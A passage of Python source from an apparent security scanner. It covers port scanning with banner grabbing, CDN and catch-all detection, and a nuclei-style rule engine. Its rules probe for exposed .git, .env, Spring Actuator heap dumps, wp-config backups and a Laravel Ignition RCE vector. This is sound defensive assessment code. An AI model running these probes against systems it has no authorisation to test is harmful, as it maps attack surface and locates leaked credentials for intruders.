            disclosure.append({"header": hdr_name, "value": v})

    return {
        "status_code": resp.status_code, "final_url": resp.url, "server": h.get("Server", "Hidden"),
        "headers": header_results, "passed": passed, "weak": weak, "total": len(checks),
        "score": round(score, 1), "grade": grade, "disclosure": disclosure,
        "issues": [x for x in header_results if x["status"] in ("weak", "missing") and x["scored"]],
    }


# ═══════════════════════════════════════════════════════════════
# MODULE: PORTS
# ═══════════════════════════════════════════════════════════════

def scan_ports(domain, extra_ports=None):
    """
    Scan common ports + any extras discovered by Shodan/Censys (passed in via extra_ports).
    Ports sourced from extra_ports are tagged with their origin.
    """
    # ── Comprehensive port list (researched: most common on public web services) ──
    KNOWN_PORTS = {
        # Web
        80:    ("HTTP",              "low"),
        81:    ("HTTP-Alt",          "low"),
        443:   ("HTTPS",             "low"),
        444:   ("HTTPS-Alt",         "low"),
        591:   ("FileMaker HTTP",    "low"),
        2082:  ("cPanel HTTP",       "medium"),
        2083:  ("cPanel HTTPS",      "medium"),
        2086:  ("WHM HTTP",          "medium"),
        2087:  ("WHM HTTPS",         "medium"),
        2095:  ("Webmail HTTP",      "medium"),
        2096:  ("Webmail HTTPS",     "medium"),
        7080:  ("HTTP-Alt",          "low"),
        8000:  ("HTTP-Dev",          "low"),
        8008:  ("HTTP-Alt",          "low"),
        8080:  ("HTTP-Proxy/Alt",    "low"),
        8081:  ("HTTP-Alt",          "low"),
        8443:  ("HTTPS-Alt",         "low"),
        8888:  ("HTTP-Dev",          "low"),
        9000:  ("HTTP-Alt/PHP-FPM",  "medium"),
        9443:  ("HTTPS-Alt",         "low"),
        10000: ("Webmin",            "high"),
        # Email
        25:    ("SMTP",              "low"),
        465:   ("SMTPS",             "low"),
        587:   ("SMTP/TLS",          "low"),
        110:   ("POP3",              "medium"),
        995:   ("POP3S",             "low"),
        143:   ("IMAP",              "medium"),
        993:   ("IMAPS",             "low"),
        # Remote access
        22:    ("SSH",               "medium"),
        23:    ("Telnet",            "critical"),
        3389:  ("RDP",               "high"),
        5900:  ("VNC",               "high"),
        5901:  ("VNC-1",             "high"),
        5902:  ("VNC-2",             "high"),
        # File transfer
        21:    ("FTP",               "high"),
        990:   ("FTPS",              "medium"),
        69:    ("TFTP",              "high"),
        115:   ("SFTP",              "medium"),
        # DNS
        53:    ("DNS",               "low"),
        # Databases (should NEVER be public)
        1433:  ("MSSQL",             "critical"),
        1521:  ("Oracle DB",         "critical"),
        3306:  ("MySQL",             "critical"),
        5432:  ("PostgreSQL",        "critical"),
        5984:  ("CouchDB",           "critical"),
        6379:  ("Redis",             "critical"),
        7474:  ("Neo4j",             "critical"),
        9042:  ("Cassandra",         "critical"),
        9200:  ("Elasticsearch",     "critical"),
        9300:  ("Elasticsearch TCP", "critical"),
        27017: ("MongoDB",           "critical"),
        27018: ("MongoDB Shard",     "critical"),
        28017: ("MongoDB HTTP",      "critical"),
        # File sharing / SMB
        139:   ("NetBIOS",           "critical"),
        445:   ("SMB",               "critical"),
        2049:  ("NFS",               "critical"),
        # Monitoring / DevOps (often exposed accidentally)
        2375:  ("Docker API (HTTP)", "critical"),
        2376:  ("Docker API (TLS)",  "high"),
        2379:  ("etcd",              "critical"),
        2380:  ("etcd Peer",         "critical"),
        4243:  ("Docker Alt",        "critical"),
        4848:  ("GlassFish Admin",   "critical"),
        4200:  ("CockroachDB Admin", "critical"),
        5601:  ("Kibana",            "high"),
        6443:  ("Kubernetes API",    "critical"),
        8001:  ("Kubernetes Alt",    "high"),
        8500:  ("Consul HTTP",       "critical"),
        8600:  ("Consul DNS",        "high"),
        9090:  ("Prometheus",        "high"),
        9091:  ("Prometheus Push",   "high"),
        9100:  ("Prometheus Node",   "high"),
        9093:  ("Alertmanager",      "high"),
        9094:  ("Alertmanager Alt",  "high"),
        9411:  ("Zipkin",            "medium"),
        16686: ("Jaeger UI",         "medium"),
        # Other services
        389:   ("LDAP",              "high"),
        636:   ("LDAPS",             "high"),
        3000:  ("Grafana/Node Dev",  "medium"),
        4000:  ("Dev Server",        "medium"),
        4567:  ("Sinatra/Dev",       "medium"),
        5000:  ("Dev Server/UPnP",   "medium"),
        5555:  ("ADB/Dev",           "high"),
        8161:  ("ActiveMQ Admin",    "critical"),
        8181:  ("HTTP-Alt",          "low"),
        8983:  ("Apache Solr",       "high"),
        11211: ("Memcached",         "critical"),
        15672: ("RabbitMQ Mgmt",     "high"),
        61616: ("ActiveMQ",          "high"),
    }

    # Merge with extra ports from Shodan/Censys intelligence
    ports_to_scan = dict(KNOWN_PORTS)
    shodan_censys_ports = set(extra_ports or [])
    for p in shodan_censys_ports:
        if p not in ports_to_scan:
            ports_to_scan[p] = ("Unknown (Shodan/Censys)", "medium")

    # ── Resolve ONCE and scan the IP directly ──
    # Reconnecting by hostname re-resolves on every socket, so round-robin DNS
    # can hit different servers and produce inconsistent "open" results.
    _ips = resolve(domain)
    target_ip = _ips["v4"][0] if _ips.get("v4") else domain

    # ── Detect "answers on every port" hosts BEFORE scanning ──
    # Probe random high ports that no real service would be listening on. If
    # they hand back a SYN-ACK, a middlebox/tarpit is answering everything and
    # a plain connect() result is meaningless.
    def _probe_raw(port, timeout=1.5):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            ok = s.connect_ex((target_ip, port)) == 0
            s.close()
            return ok
        except Exception:
            return False

    import random as _rnd
    decoy_ports = _rnd.sample([p for p in range(20000, 64000) if p not in ports_to_scan], 5)
    with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex0:
        decoy_open = sum(1 for r in ex0.map(_probe_raw, decoy_ports) if r)
    port_catchall = decoy_open >= 3   # majority of impossible ports "open"

    def scan_one(item):
        port, (svc, risk) = item
        source = "shodan_censys" if port in shodan_censys_ports and port not in KNOWN_PORTS else "scan"
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.5)
            result = s.connect_ex((target_ip, port))
            if result == 0:
                # Port is open — try to grab banner
                banner = ""
                try:
                    s.settimeout(2)
                    # Send probe appropriate to service type
                    if port in (80, 8080, 8000, 8008, 8081, 8888):
                        s.send(b"HEAD / HTTP/1.0\r\nHost: " + domain.encode() + b"\r\n\r\n")
                    elif port in (443, 8443, 9443, 4443):
                        pass  # TLS — can't banner without handshake via raw socket
                    elif port == 21:
                        pass   # FTP sends banner on connect
                    elif port == 25:
                        s.send(b"EHLO kumo\r\n")
                    elif port == 22:
                        pass   # SSH sends banner on connect
                    raw = s.recv(512)
                    banner = raw.decode("utf-8", errors="replace").strip()[:200]
                    # Extract version-like strings for key protocols
                    banner = banner.replace("\r\n", " | ").replace("\n", " | ")
                except Exception:
                    pass
                s.close()
                return {
                    "port":    port,
                    "service": svc,
                    "risk":    risk,
                    "open":    True,
                    "source":  source,
                    "banner":  banner,
                    "version": _extract_version(banner, svc),
                }
            s.close()
            return {"port": port, "service": svc, "risk": risk, "open": False, "source": source, "banner": "", "version": ""}
        except Exception:
            return {"port": port, "service": svc, "risk": risk, "open": False, "source": source, "banner": "", "version": ""}

    with concurrent.futures.ThreadPoolExecutor(max_workers=50) as ex:
        results = sorted(ex.map(scan_one, ports_to_scan.items()), key=lambda x: x["port"])

    open_ports = [r for r in results if r["open"]]

    # ── Anti-false-positive pass ──────────────────────────────────────────
    # Some networks (transparent proxies, load balancers, IPS/tarpits, certain
    # hosting providers) answer the TCP handshake on EVERY port, which makes an
    # ordinary scan report all 70+ ports as "open". We detected that above by
    # probing random unused high ports. When it happens, a bare SYN-ACK proves
    # nothing, so only ports backed by real evidence are kept.
    if port_catchall:
        verified, filtered = [], []
        for p in open_ports:
            if _verify_port(target_ip, domain, p["port"], p.get("banner", "")):
                p["confidence"] = "confirmed"
                verified.append(p)
            else:
                p["confidence"] = "unverified"
                filtered.append(p)
        for p in results:
            if p["open"] and p not in verified:
                p["open"] = False
                p["filtered_reason"] = "host answers on every port (catch-all) — no service evidence"
        open_ports = verified
    else:
        # Normal host: re-check each open port once to drop transient/flaky hits.
        def recheck(p):
            if p.get("banner"):
                p["confidence"] = "confirmed"
                return True
            try:
                s2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s2.settimeout(2.0)
                ok = s2.connect_ex((target_ip, p["port"])) == 0
                s2.close()
                p["confidence"] = "confirmed" if ok else "unverified"
                return ok
            except Exception:
                p["confidence"] = "unverified"
                return False

        if open_ports:
            with concurrent.futures.ThreadPoolExecutor(max_workers=min(20, len(open_ports))) as ex2:
                keep = list(ex2.map(recheck, open_ports))
            confirmed = [p for p, k in zip(open_ports, keep) if k]
            dropped = {p["port"] for p, k in zip(open_ports, keep) if not k}
            for p in results:
                if p["port"] in dropped:
                    p["open"] = False
                    p["filtered_reason"] = "did not respond on re-check (transient)"
            open_ports = confirmed

    # ── CDN edge attribution ──────────────────────────────────────────────
    # When the target resolves to a CDN, the ports that answer belong to the
    # edge, not the origin. They stay in the output (knowing a site is proxied
    # matters) but are labelled and stripped of risk, so an operator is never
    # handed "Kubernetes API open" for what is really Cloudflare's :8443.
    cdn = _cdn_identity(target_ip, domain)
    edge_ports = 0
    if cdn:
        edge_set = _CLOUDFLARE_EDGE_PORTS if cdn == "cloudflare" else {80, 443, 8080, 8443}
        for p in results:
            if p["open"] and p["port"] in edge_set:
                p["edge"] = cdn
                p["risk"] = "info"
                p["confidence"] = "edge"
                p["service"] = f"{p['service']} (via {cdn} edge)"
                edge_ports += 1
        open_ports = [p for p in results if p["open"]]

    origin_ports = [p for p in open_ports if not p.get("edge")]

    return {
        "results":       results,
        "open":          open_ports,
        "origin_open":   origin_ports,
        "total_scanned": len(ports_to_scan),
        "from_intel":    len(shodan_censys_ports),
        "target_ip":     target_ip,
        "cdn":           cdn,
        "edge_ports":    edge_ports,
        "cdn_note":      (f"{domain} resolves to the {cdn} edge ({target_ip}). "
                          f"{edge_ports} open port(s) belong to that edge and are "
                          f"open on every {cdn}-proxied domain — they are not the "
                          f"origin's attack surface. The origin was not reached." )
                         if cdn else "",
        "port_catchall": port_catchall,
        "catchall_note": ("Host answered on random unused ports — a firewall/proxy "
                          "accepts every connection. Only ports with real service "
                          "evidence are reported.") if port_catchall else "",
    }


# ═══════════════════════════════════════════════════════════════
# SHARED: CDN / REVERSE-PROXY EDGE DETECTION
# ═══════════════════════════════════════════════════════════════
# A domain behind Cloudflare resolves to Cloudflare's edge, and that edge
# accepts connections on a fixed set of ports for EVERY proxied domain. A port
# scan therefore reports the same handful of "open" ports on every Cloudflare
# site — with real TLS handshakes behind them, so banner verification confirms
# them. They are genuinely open; they are just not the customer's origin, and
# reporting them as the target's attack surface is misleading.

# Cloudflare's published IPv4 ranges (www.cloudflare.com/ips/).
_CLOUDFLARE_V4 = (
    "173.245.48.0/20", "103.21.244.0/22", "103.22.200.0/22", "103.31.4.0/22",
    "141.101.64.0/18", "108.162.192.0/18", "190.93.240.0/20", "188.114.96.0/20",
    "197.234.240.0/22", "198.41.128.0/17", "162.158.0.0/15", "104.16.0.0/13",
    "104.24.0.0/14", "172.64.0.0/13", "131.0.72.0/22",
)

# The ports Cloudflare's edge proxies for HTTP(S). Open on every proxied domain.
_CLOUDFLARE_EDGE_PORTS = {80, 443, 2052, 2053, 2082, 2083, 2086, 2087,
                          2095, 2096, 8080, 8443, 8880}

_FASTLY_V4 = ("151.101.0.0/16", "199.232.0.0/16", "23.235.32.0/20", "43.249.72.0/22")
_SUCURI_V4 = ("192.88.134.0/23", "185.93.228.0/22", "66.248.200.0/22")


def _ip_in_ranges(ip, ranges):
    try:
        import ipaddress
        addr = ipaddress.ip_address(ip)
        return any(addr in ipaddress.ip_network(c) for c in ranges)
    except Exception:
        return False


def _cdn_identity(ip, domain=None):
    """
    Name the CDN/WAF edge in front of a target, or None.

    IP ranges are checked first because they are authoritative; a response
    header check is the fallback for providers whose ranges are not pinned here.
    """
    if _ip_in_ranges(ip, _CLOUDFLARE_V4):
        return "cloudflare"
    if _ip_in_ranges(ip, _FASTLY_V4):
        return "fastly"
    if _ip_in_ranges(ip, _SUCURI_V4):
        return "sucuri"
    if not domain or not HAS_REQUESTS:
        return None
    try:
        r = requests.get(f"https://{domain}/", timeout=6, verify=False,
                         allow_redirects=False,
                         headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36"})
        h = {k.lower(): str(v).lower() for k, v in r.headers.items()}
        if "cf-ray" in h or h.get("server", "") == "cloudflare":
            return "cloudflare"
        if "x-served-by" in h and "fastly" in h.get("x-served-by", ""):
            return "fastly"
        if "x-sucuri-id" in h:
            return "sucuri"
        if "x-akamai-transformed" in h or "akamai" in h.get("server", ""):
            return "akamai"
        if "x-amz-cf-id" in h or h.get("via", "").find("cloudfront") >= 0:
            return "cloudfront"
    except Exception:
        pass
    return None


def _verify_port(ip, hostname, port, banner=""):
    """
    Prove a port really hosts a service (used when the host answers on every
    port). A bare TCP handshake is not enough — we need application-layer
    evidence: a service banner, a TLS handshake, or a valid HTTP reply.
    """
    if banner and len(banner.strip()) >= 4:
        return True
    # TLS-capable ports: a successful handshake proves a real TLS service
    if port in (443, 465, 636, 993, 995, 8443, 9443, 4443, 2083, 2087, 2096):
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            with socket.create_connection((ip, port), timeout=3) as raw:
                with ctx.wrap_socket(raw, server_hostname=hostname) as ss:
                    return bool(ss.version())
        except Exception:
            return False
    # HTTP-ish ports: require a real HTTP status line
    if port in (80, 81, 591, 2082, 2086, 2095, 7080, 8000, 8008, 8080, 8081,
                8181, 8888, 9000, 3000, 5000, 5601, 9090, 9200, 15672, 10000):
        try:
            with socket.create_connection((ip, port), timeout=3) as raw:
                ua = profile_user_agent(hostname, default="Mozilla/5.0")
                raw.sendall(b"GET / HTTP/1.1\r\nHost: " + hostname.encode() +
                            b"\r\nUser-Agent: " + ua.encode("latin-1", "replace") +
                            b"\r\nConnection: close\r\n\r\n")
                data = raw.recv(256)
            return data.startswith(b"HTTP/")
        except Exception:
            return False
    # Anything else: try to read a banner directly
    try:
        with socket.create_connection((ip, port), timeout=3) as raw:
            raw.settimeout(2.5)
            data = raw.recv(128)
        return len(data.strip()) >= 4
    except Exception:
        return False


# ═══════════════════════════════════════════════════════════════
# NUCLEI-STYLE MATCHER ENGINE + RULE PLAYBOOK
# ═══════════════════════════════════════════════════════════════
# Mirrors the matcher model used by ProjectDiscovery's nuclei templates:
#   matchers: [{type: status|word|regex|size|dsl, part: body|header|all,
#               words/regex/status/size, condition: and|or, negative: bool}]
#   matchers_condition: and|or
#
# Following nuclei's own guidance, a rule must never rely on a status code
# alone — every rule pairs a *product identification* matcher with a
# *vulnerability indication* matcher, combined with `matchers_condition: and`.

def _resp_part(resp, part, scrub=None):
    """
    Extract the requested part of a response, nuclei-style.

    `scrub` removes the requested path (and its segments) from the text first,
    so a server echoing the URL back can never satisfy a product matcher.
    """
    def _body_text(r):
        """
        Decode the body for matching, without trusting charset auto-detection.

        requests falls back to chardet when a response has no charset, and on a
        binary file full of NUL bytes that guesses something like UTF-16 and
        returns mojibake — which is why the .DS_Store rule never matched its own
        "Bud1" magic. Decoding the raw bytes directly keeps byte signatures
        intact, and latin-1 maps every byte to a character so nothing is lost.
        """
        raw = getattr(r, "content", None)
        if raw is None:
            return getattr(r, "text", "") or ""
        if isinstance(raw, str):
            return raw
        try:
            return raw.decode("utf-8")
        except Exception:
            return raw.decode("latin-1", "replace")

    try:
        if part == "header":
            text = "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
        elif part == "body":
            text = _body_text(resp)
        elif part == "all":
            hdr = "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
            text = hdr + "\n\n" + _body_text(resp)
        else:
            return ""
    except Exception:
        return ""
    if scrub:
        for variant in scrub:
            if variant:
                text = text.replace(variant, " ")
    return text


# Tokens that carry no product evidence on their own. A ported rule whose only
# satisfied word is one of these has matched the shape of ordinary web traffic,
# not the product it claims to have found. Punctuation and quoting are stripped
# before the comparison, so "title", '"title"' and '"title":' all count as weak.
_WEAK_EVIDENCE = {
    "admin", "login", "logout", "password", "username", "user", "users", "error",
    "errors", "true", "false", "null", "none", "index", "home", "page", "pages",
    "welcome", "search", "submit", "form", "name", "title", "email", "sign in",
    "log in", "dashboard", "settings", "setting", "status", "version", "data",
    "id", "ids", "type", "value", "values", "server", "content", "text", "code",
    "message", "messages", "success", "ok", "yes", "no", "time", "timestamp",
    "date", "created", "updated", "method", "url", "uri", "path", "route",
    "routes", "memory", "location", "comment", "comments", "description",
    "profile", "build", "builds", "token", "key", "keys", "count", "total",
    "list", "items", "item", "result", "results", "query", "response",
    "request", "session", "config", "log", "logs", "info", "debug", "state",
    "label", "labels", "size", "length", "start", "end", "next", "prev",
    "title:", "handle", "link", "links", "href", "self", "meta", "html", "body",
    "head", "script", "style", "div", "span", "test", "demo", "example",
    # structured-but-ubiquitous keys: present in almost every JSON/HAL API
    "_links", "_embedded", "pageid", "page_id", "user_id", "userid", "item_id",
    "created_at", "updated_at", "is_active", "first_name", "last_name",
    "content-type", "application/json", "text/html", "api", "v1", "v2",
    "management", "console", "overview", "account", "accounts", "service",
    "services", "platform", "report", "reports", "metrics", "health", "ready",
    "enabled", "disabled", "active", "inactive", "default", "general",
}


def _norm_token(w):
    """Strip quoting/punctuation so matcher words compare like plain tokens."""
    return (w or "").strip().strip('"\'`:,;=<>[](){} \t').lower()


def _is_strong_evidence(word):
    """
    True if a matcher word is specific enough to prove a product by itself.

    Specificity is decided by the curated weak list above rather than by length,
    because real product tokens are often short ("traefik", "grafana", "swagger",
    or a health enum like "UP") while the tokens that cause false positives are
    ordinary web vocabulary, which the list enumerates.
    """
    tok = _norm_token(word)
    if not tok or tok in _WEAK_EVIDENCE:
        return False
    return len(tok) >= 2


def _matcher_has_strong_hit(resp, m, scrub=None):
    """
    True if this word matcher was satisfied by at least one specific word.

    Nuclei templates often list several alternative indicators. Kumo's porting
    pipeline flattened every template's word blocks into a single OR list and
    dropped their `condition: and`, so one generic token ("title", "version",
    "profile") was enough to claim a finding — the single largest source of
    false positives in the playbook. This measures whether a matcher brought
    real product evidence, so the rule can insist on having some.

    A list that is one word in several casings ("traefik"/"Traefik") counts as a
    single alternative, not a menu of weak options.
    """
    if m.get("type", "word") != "word" or m.get("negative"):
        return False
    words = m.get("words", []) or []
    if not words:
        return False
    hay = _resp_part(resp, m.get("part", "body"), scrub)
    if not m.get("case_sensitive"):
        hay = hay.lower()
        probe = [(w, w.lower()) for w in words]
    else:
        probe = [(w, w) for w in words]
    matched = [w for w, needle in probe if needle in hay]
    if not matched:
        return False
    if len({_norm_token(w) for w in words}) <= 1:
        return True
    return any(_is_strong_evidence(w) for w in matched)


def _vparse(v):
    """'8.3.7-1ubuntu2' -> (8, 3, 7). Trailing build/distro cruft is ignored."""
    import re as _r
    m = _r.match(r'\s*v?(\d+)(?:\.(\d+))?(?:\.(\d+))?', str(v or ""))
    if not m:
        return None
    return tuple(int(g) if g else 0 for g in m.groups())


def _vcmp(a, b):
    """Compare two version strings. -1, 0 or 1; None if either is unparseable."""
    pa, pb = _vparse(a), _vparse(b)
    if pa is None or pb is None:
        return None
    return (pa > pb) - (pa < pb)


def _match_version(resp, m):
    """
    Evaluate a `version` matcher: is the advertised software version in a
    known-vulnerable range?

    This exists because a word matcher cannot do arithmetic on a version, so
    version-boundary CVEs could not be expressed as rules at all. The matcher is
    deliberately strict about evidence:

      * the version must be READ from the response, via `regex` against the
        chosen part. No version found means no match — never a guess, and never
        a finding inferred from the product merely being present.
      * `fixed_in` maps a branch prefix to the release that fixed it. A version
        in a listed branch is affected only below that release.
      * a branch with no entry in `fixed_in` is affected only if
        `unfixed_branches_affected` is set, which is how an end-of-life branch
        that will never receive a fix is expressed.
      * `min_affected` bounds the bottom, so ancient unrelated versions and
        garbage parses do not match.

    Shape:
        {"type": "version", "part": "header",
         "regex": r'X-Powered-By:\\s*PHP/([\\d.]+)',
         "min_affected": "5.4.0",
         "fixed_in": {"8.2": "8.2.35", "8.3": "8.3.36"},
         "unfixed_branches_affected": true}
    """
    import re as _r
    hay = _resp_part(resp, m.get("part", "header"))
    if not hay:
        return False
    found = None
    for pat in (m.get("regex") or []) if isinstance(m.get("regex"), list) else [m.get("regex")]:
        if not pat:
            continue
        mm = _r.search(pat, hay, 0 if m.get("case_sensitive") else _r.I)
        if mm:
            found = (mm.group(1) if mm.groups() else mm.group(0)).strip()
            break
    if not found or _vparse(found) is None:
        return False          # no version advertised → nothing proven

    if m.get("min_affected") and (_vcmp(found, m["min_affected"]) or 0) < 0:
        return False
    if m.get("max_affected") and (_vcmp(found, m["max_affected"]) or 0) > 0:
        return False

    parts = _vparse(found)
    fixed = m.get("fixed_in") or {}
    # Match the most specific branch prefix this version belongs to ("8.3"
    # before "8"), so a per-branch fix table behaves the way its author wrote it.
    for depth in (2, 1):
        branch = ".".join(str(x) for x in parts[:depth])
        if branch in fixed:
            return (_vcmp(found, fixed[branch]) or 0) < 0
    return bool(m.get("unfixed_branches_affected"))


def _match_one(resp, m, scrub=None):
    """Evaluate a single matcher against a response. Returns True/False."""
    mtype = m.get("type", "word")
    result = False
    try:
        if mtype == "status":
            result = resp.status_code in m.get("status", [])

        elif mtype == "size":
            sizes = m.get("size", [])
            n = len(resp.content)
            result = any(n == s for s in sizes) if sizes else False
            if "min_size" in m:
                result = n >= m["min_size"]
            if "max_size" in m:
                result = result and n <= m["max_size"] if "min_size" in m else n <= m["max_size"]

        elif mtype == "word":
            hay = _resp_part(resp, m.get("part", "body"), scrub)
            if not m.get("case_sensitive"):
                hay = hay.lower()
                words = [w.lower() for w in m.get("words", [])]
            else:
                words = m.get("words", [])
            cond = m.get("condition", "or")
            hits = [w in hay for w in words]
            result = all(hits) if cond == "and" else any(hits)

        elif mtype == "version":
            result = _match_version(resp, m)

        elif mtype == "rawfile":
            # the response carries the file the path names (not an HTML page)
            result = _rawfile_validated(m.get("path", ""), resp.content)

        elif mtype == "not_echo":
            # an HTML page that only repeats the requested path is not evidence
            result = not (_looks_like_html(resp.content) and _echoes_path(resp, m.get("path", "")))

        elif mtype == "regex":
            import re as _r
            hay = _resp_part(resp, m.get("part", "body"), scrub)
            flags = 0 if m.get("case_sensitive") else _r.I
            pats = m.get("regex", [])
            cond = m.get("condition", "or")
            hits = [bool(_r.search(p, hay, flags)) for p in pats]
            result = all(hits) if cond == "and" else any(hits)

        elif mtype == "dsl":
            # Tiny safe DSL: supports the handful of expressions we need.
            body = _resp_part(resp, "body", scrub)
            ctx = {
                "status_code": resp.status_code,
                "content_length": len(resp.content),
                "body": body,
                "header": _resp_part(resp, "header"),
                "contains": lambda h, n: n.lower() in (h or "").lower(),
                "len": len,
                "not_html": not _looks_like_html(resp.content),
            }
            hits = []
            for expr in m.get("dsl", []):
                try:
                    hits.append(bool(eval(expr, {"__builtins__": {}}, ctx)))
                except Exception:
                    hits.append(False)
            cond = m.get("condition", "or")
            result = all(hits) if cond == "and" else any(hits)
    except Exception:
        result = False

    return (not result) if m.get("negative") else result


def _eval_rule(resp, rule, scrub=None):
    """Evaluate all matchers of a rule with its matchers_condition."""
    matchers = rule.get("matchers", [])
    if not matchers:
        return False
    # A rule that claims a raw file is exposed cannot be satisfied by an HTML
    # page: a CMS article mentioning DB_PASSWORD or aws_access_key_id is not an
    # exposed credentials file. Rules that deliberately target an HTML product
    # page (panels, dashboards) are unaffected — this only applies to paths that
    # name a config/secret file.
    if _is_rawfile_path(rule.get("path", "")):
        try:
            if _looks_like_html(resp.content):
                return False
        except Exception:
            pass
    cond = rule.get("matchers_condition", "and")
    results = [_match_one(resp, m, scrub) for m in matchers]
    fired = all(results) if cond == "and" else any(results)
    if not fired:
        return False

    # Evidence floor: a rule that identifies a product by words must have at
    # least one word matcher satisfied by a specific token. Supporting matchers
    # built from generic vocabulary ("<form", "login") are fine alongside a
    # strong one, but they cannot carry a finding on their own.
    # A satisfied version matcher is strong evidence on its own: it read a real
    # version out of the response and compared it against a fix boundary.
    if any(ok and m.get("type") == "version" for m, ok in zip(matchers, results)):
        return True
    word_matchers = [m for m, ok in zip(matchers, results)
                     if ok and m.get("type", "word") == "word" and not m.get("negative")]
    if word_matchers and not any(_matcher_has_strong_hit(resp, m, scrub) for m in word_matchers):
        return False
    return True


# ── The playbook: each rule identifies the PRODUCT and the EXPOSURE ──
VULN_RULES = [
    {
        "id": "git-config", "name": "Git Config Exposed", "severity": "high",
        "path": "/.git/config", "matchers_condition": "and",
        "description": "Exposed .git/config reveals repository URLs and may allow full source recovery",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["[core]", "repositoryformatversion"], "condition": "and"},
            {"type": "dsl", "dsl": ["not_html"]},
        ],
    },
    {
        "id": "git-head", "name": "Git HEAD Exposed", "severity": "high",
        "path": "/.git/HEAD", "matchers_condition": "and",
        "description": "Exposed .git/HEAD confirms a downloadable git repository",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "regex", "part": "body", "regex": [r"^ref:\s+refs/"]},
            {"type": "dsl", "dsl": ["content_length < 200"]},
        ],
    },
    {
        "id": "env-file", "name": "Environment File Exposed", "severity": "critical",
        "path": "/.env", "matchers_condition": "and",
        "description": "A .env file with live credentials is publicly readable",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "regex", "part": "body",
             "regex": [r"(?m)^\s*(APP_KEY|APP_ENV|DB_PASSWORD|DB_HOST|DB_DATABASE|SECRET_KEY|AWS_ACCESS_KEY_ID|MAIL_HOST|REDIS_HOST)\s*="]},
            {"type": "dsl", "dsl": ["not_html"]},
        ],
    },
    {
        "id": "ds-store", "name": ".DS_Store Exposed", "severity": "medium",
        "path": "/.DS_Store", "matchers_condition": "and",
        "description": "macOS .DS_Store leaks the directory listing of the web root",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["Bud1"]},
        ],
    },
    {
        "id": "phpinfo", "name": "phpinfo() Exposed", "severity": "high",
        "path": "/phpinfo.php", "matchers_condition": "and",
        "description": "phpinfo() discloses full PHP configuration, paths and environment",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body",
             "words": ["phpinfo()", "PHP Version", "Configuration File"], "condition": "and"},
        ],
    },
    {
        "id": "laravel-debug", "name": "Laravel Debug Mode / Ignition", "severity": "critical",
        "path": "/_ignition/health-check", "matchers_condition": "and",
        "description": "Laravel Ignition debug endpoint reachable (RCE vector in CVE-2021-3129)",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["\"can_execute_commands\"", "ignition"], "condition": "or"},
            {"type": "word", "part": "header", "words": ["application/json"]},
        ],
    },
    {
        "id": "wp-config-bak", "name": "WordPress Config Backup Exposed", "severity": "critical",
        "path": "/wp-config.php.bak", "matchers_condition": "and",
        "description": "wp-config backup exposes database credentials and auth salts",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["DB_NAME", "DB_PASSWORD"], "condition": "and"},
        ],
    },
    {
        "id": "spring-actuator-env", "name": "Spring Actuator /env Exposed", "severity": "critical",
        "path": "/actuator/env", "matchers_condition": "and",
        "description": "Spring Boot Actuator env endpoint leaks configuration and secrets",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body",
             "words": ["propertySources", "systemEnvironment", "applicationConfig"], "condition": "or"},
            {"type": "word", "part": "header", "words": ["json"]},
        ],
    },
    {
        "id": "spring-heapdump", "name": "Spring Actuator Heap Dump", "severity": "critical",
        "path": "/actuator/heapdump", "matchers_condition": "and",
        "description": "Heap dump download exposes in-memory credentials and tokens",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "header",
             "words": ["application/octet-stream", "application/vnd"], "condition": "or"},
            {"type": "dsl", "dsl": ["content_length > 100000"]},
        ],
    },
    {
        "id": "swagger-spec", "name": "Swagger/OpenAPI Spec Exposed", "severity": "medium",
        "path": "/swagger.json", "matchers_condition": "and",
        "description": "API specification publicly readable — maps the full API surface",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body", "words": ["\"swagger\"", "\"openapi\""], "condition": "or"},
            {"type": "word", "part": "body", "words": ["\"paths\""]},
        ],
    },
    {
        "id": "jenkins-panel", "name": "Jenkins Dashboard Exposed", "severity": "high",
        "path": "/", "matchers_condition": "and",
        "description": "Jenkins instance reachable — check for anonymous read/build access",
        "matchers": [
            {"type": "status", "status": [200, 403]},
            {"type": "word", "part": "all", "words": ["X-Jenkins", "Dashboard [Jenkins]", "jenkins-session"], "condition": "or"},
        ],
    },
    {
        "id": "kibana-panel", "name": "Kibana Dashboard Exposed", "severity": "high",
        "path": "/app/kibana", "matchers_condition": "and",
        "description": "Kibana UI reachable without authentication",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "all", "words": ["kbn-name", "kibana-body", "\"kibana\""], "condition": "or"},
        ],
    },
    {
        "id": "elasticsearch", "name": "Elasticsearch Exposed", "severity": "critical",
        "path": "/_cluster/health", "matchers_condition": "and",
        "description": "Elasticsearch cluster API reachable without authentication",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "word", "part": "body",
             "words": ["cluster_name", "number_of_nodes", "active_shards"], "condition": "and"},
        ],
    },
    {
        "id": "prometheus-metrics", "name": "Prometheus Metrics Exposed", "severity": "medium",
        "path": "/metrics", "matchers_condition": "and",
        "description": "Prometheus metrics leak internal service and host details",
        "matchers": [
            {"type": "status", "status": [200]},
            {"type": "regex", "part": "body", "regex": [r"(?m)^# (HELP|TYPE) "]},
        ],
    },
    {
